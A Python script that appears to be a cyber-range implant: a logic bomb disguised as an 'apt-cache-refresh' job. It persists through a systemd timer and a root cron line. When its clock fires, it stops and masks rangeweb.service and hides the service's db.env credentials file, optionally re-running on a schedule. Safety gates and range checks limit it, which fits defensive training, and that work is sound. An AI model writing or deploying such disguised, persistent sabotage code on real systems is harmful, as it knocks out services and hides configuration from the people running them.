#!/usr/bin/env python3
"""apt-cache-refresh: the tier-6 logic bomb.

Looks like a routine cache refresh: appends one timestamped line to its own
log. When the leaver-bomb clock fires (guard.fired) and its persistence is
still installed (the timer unit AND the root cron line - either kept alone
disarms it), it performs the manifest actions through the shared guard:

    stop-unit rangeweb.service
    mask-unit rangeweb.service
    move-file /opt/rangeweb/db.env /opt/rangeweb/.db.env.rre

Pieces already done are skipped (unit state / file presence), so a re-hit is
cheap and never spams the journal. With REHITS=1 it redoes them every
REHIT_MIN while the door exists. DEADLINE_EPOCH in helper.env is build-time
evidence only - the clock decides. Short runs: no poll loop needed;
guard.check() covers the stop flag and range membership.
"""

import os
import subprocess
import sys
import time
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

DATA = os.path.join(HERE, "data")
HELPER_ENV = os.path.join(HERE, "helper.env")
TIMER = "/etc/systemd/system/apt-cache-refresh.timer"
CRON_MARKER = "/usr/local/lib/apt-refresh/refresh"   # the root cron line
UNIT = "rangeweb.service"
DBENV = "/opt/rangeweb/db.env"
DBENV_MOVED = "/opt/rangeweb/.db.env.rre"


def read_state():
    """helper.env as a flat dict (DEADLINE_EPOCH evidence + bomb state)."""
    st = {}
    try:
        with open(HELPER_ENV) as fh:
            for line in fh:
                line = line.strip()
                if line and "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    st[k.strip()] = v.strip()
    except OSError:
        pass
    return st


def write_state(st):
    """Atomically rewrite helper.env (tmp + rename in the same directory);
    refresh.py runs as root, so this is always writable."""
    tmp = HELPER_ENV + ".tmp"
    try:
        with open(tmp, "w") as fh:
            for k in ("DEADLINE_EPOCH", "BOMB_FIRED", "NEXT_REHIT"):
                if st.get(k) is not None:
                    fh.write("%s=%s\n" % (k, st[k]))
        os.replace(tmp, HELPER_ENV)
    except OSError:
        try:
            os.unlink(tmp)
        except OSError:
            pass


def load_gates():
    """DESTRUCTIVE/REHITS/REHIT_MIN from /etc/range-implants/guard.env."""
    g = {"DESTRUCTIVE": "0", "REHITS": "0", "REHIT_MIN": "30"}
    try:
        with open(guard.GUARD_ENV_PATH) as fh:
            for line in fh:
                line = line.strip()
                if "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    if k.strip() in g:
                        g[k.strip()] = v.strip()
    except OSError:
        pass
    return g


def door_exists():
    """The bomb's persistence: the timer unit AND the root cron line, both
    still installed. Removing either disarms the bomb."""
    if not os.path.exists(TIMER):
        return False
    try:
        r = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
        return r.returncode == 0 and CRON_MARKER in r.stdout
    except OSError:
        return False


def unit_state():
    """(is_active, is_masked) for the rival unit, readable without root."""
    active = masked = False
    try:
        a = subprocess.run(["systemctl", "is-active", UNIT],
                           capture_output=True, text=True)
        active = a.stdout.strip() == "active"
        e = subprocess.run(["systemctl", "is-enabled", UNIT],
                           capture_output=True, text=True)
        masked = e.stdout.strip() == "masked"
    except OSError:
        pass
    return active, masked


def bomb():
    """Perform the three manifest actions, skipping pieces already done."""
    active, masked = unit_state()
    if active:
        guard.disrupt("stop-unit", UNIT)
    if not masked:
        guard.disrupt("mask-unit", UNIT)
    if os.path.isfile(DBENV):
        guard.disrupt("move-file", DBENV, DBENV_MOVED)
    # db.env already moved (or never there): nothing to move - leave .rre alone


def main():
    guard.check(dest=None, path=[os.path.join(HERE, "refresh.log"), DATA],
                root=HERE, stop_flag=guard.STOP_FLAG)
    with open(os.path.join(HERE, "refresh.log"), "a") as fh:
        fh.write("[%s] apt cache refresh check\n"
                 % datetime.now(timezone.utc).isoformat())
    # The clock decides; DEADLINE_EPOCH in helper.env is evidence only.
    if not guard.fired("leaver-bomb"):
        return 0
    if not door_exists():
        return 0                      # bomb disarmed: persistence removed
    gates = load_gates()
    if gates["DESTRUCTIVE"] != "1":
        return 0                      # gate off: the guard would refuse anyway
    rehits = gates["REHITS"] == "1"
    try:
        rehit_min = int(gates["REHIT_MIN"])
    except ValueError:
        rehit_min = 30
    st = read_state()
    now = int(time.time())
    first = not st.get("BOMB_FIRED")
    if first or (rehits and now >= int(st.get("NEXT_REHIT", 0))):
        bomb()
        st["BOMB_FIRED"] = "1"
        if rehits:
            st["NEXT_REHIT"] = str(now + rehit_min * 60)
        write_state(st)
    return 0


if __name__ == "__main__":
    sys.exit(main())